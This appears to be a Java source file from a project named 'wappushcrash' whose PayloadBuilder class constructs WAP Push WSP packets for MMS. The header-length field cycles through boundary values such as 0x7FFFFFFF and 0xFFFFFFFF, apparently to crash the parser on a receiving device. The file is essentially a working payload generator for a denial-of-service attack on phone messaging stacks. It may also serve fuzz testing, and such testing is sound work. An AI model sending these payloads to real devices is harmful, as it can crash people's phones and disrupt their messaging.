package com.markb.wappushcrash;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.List;

public class PayloadBuilder {

    public static final int TRANSACTION_ID = 0x01;
    public static final int PDU_TYPE_PUSH = 0x06;
    public static final int CONTENT_TYPE_MMS = 0x3E;

    // لیست مقادیر مرزی برای حالت Sweep
    public static final long[] SWEEP_VALUES = {
            0x00L, 0x7FL, 0x80L, 0x3FFFL,
            0x7FFFFFFEL, 0x7FFFFFFFL, 0x80000000L,
            0x80000001L, 0xFFFFFFFEL, 0xFFFFFFFFL
    };

    private static int sweepIndex = 0;

    public static byte[] encodeUintvar(long value) {
        if (value < 0) throw new IllegalArgumentException("uintvar is unsigned");
        if (value == 0) return new byte[]{0x00};

        List<Byte> groups = new ArrayList<>();
        long v = value;
        while (v > 0) {
            groups.add((byte) (v & 0x7F));
            v >>= 7;
        }

        ByteArrayOutputStream out = new ByteArrayOutputStream();
        for (int i = groups.size() - 1; i >= 0; i--) {
            byte g = groups.get(i);
            boolean last = (i == 0);
            out.write(last ? g : (g | 0x80));
        }
        return out.toByteArray();
    }

    public static byte[] buildWsp(long headerLength) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(TRANSACTION_ID);
        out.write(PDU_TYPE_PUSH);
        try {
            out.write(encodeUintvar(headerLength));
        } catch (Exception e) {
            e.printStackTrace();
        }
        out.write(0x80 | CONTENT_TYPE_MMS); // 0x80 | 0x3E = 0xBE
        return out.toByteArray();
    }

    public static long getNextSweepValue() {
        long val = SWEEP_VALUES[sweepIndex];
        sweepIndex = (sweepIndex + 1) % SWEEP_VALUES.length;
        return val;
    }

    public static void resetSweep() {
        sweepIndex = 0;
    }
}
